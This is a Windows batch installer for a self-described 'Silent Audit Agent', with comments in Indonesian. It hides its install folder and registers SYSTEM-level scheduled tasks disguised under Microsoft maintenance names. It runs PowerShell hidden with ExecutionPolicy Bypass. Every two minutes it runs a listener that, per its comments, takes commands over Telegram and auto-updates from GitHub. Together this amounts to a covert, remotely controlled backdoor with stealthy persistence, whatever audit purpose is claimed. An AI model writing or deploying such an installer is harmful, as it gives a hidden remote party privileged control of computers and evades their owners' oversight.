@echo off
title Setup Silent Audit Agent v5.1
mkdir "C:\ProgramData\IT_Audit_Agent" >nul 2>&1
xcopy "%~dp0*" "C:\ProgramData\IT_Audit_Agent\" /E /Y /I >nul
attrib +h "C:\ProgramData\IT_Audit_Agent"

:: Bersihkan sisa log atau antrean update lama jika terbawa saat copy
del /f /q "C:\ProgramData\IT_Audit_Agent\last_update.txt" >nul 2>&1
rmdir /s /q "C:\ProgramData\IT_Audit_Agent\Logs" >nul 2>&1

:: 1. Jadwal Audit Otomatis Tiap Hari Jam 10:00 Pagi (Invisible / SYSTEM)
schtasks /create /tn "Microsoft\Windows\Maintenance\SysHealthAudit" /tr "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Audit-Silent.ps1" /sc daily /st 10:00 /ru SYSTEM /rl HIGHEST /f >nul

:: 2. Jadwal Pengecekan Perintah Telegram & Auto-Update Tiap 2 Menit (Invisible / SYSTEM)
schtasks /create /tn "Microsoft\Windows\Maintenance\SysHealthSync" /tr "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Bot-Listener.ps1" /sc minute /mo 2 /ru SYSTEM /rl HIGHEST /f >nul

:: 3. Tarik update terbaru dari GitHub lalu jalankan audit perdana
powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\ProgramData\IT_Audit_Agent\Updater-Silent.ps1
schtasks /run /tn "Microsoft\Windows\Maintenance\SysHealthAudit" >nul

echo Setup selesai! Agent v5.1 terpasang dengan Auto-Update GitHub.
timeout /t 3 >nul
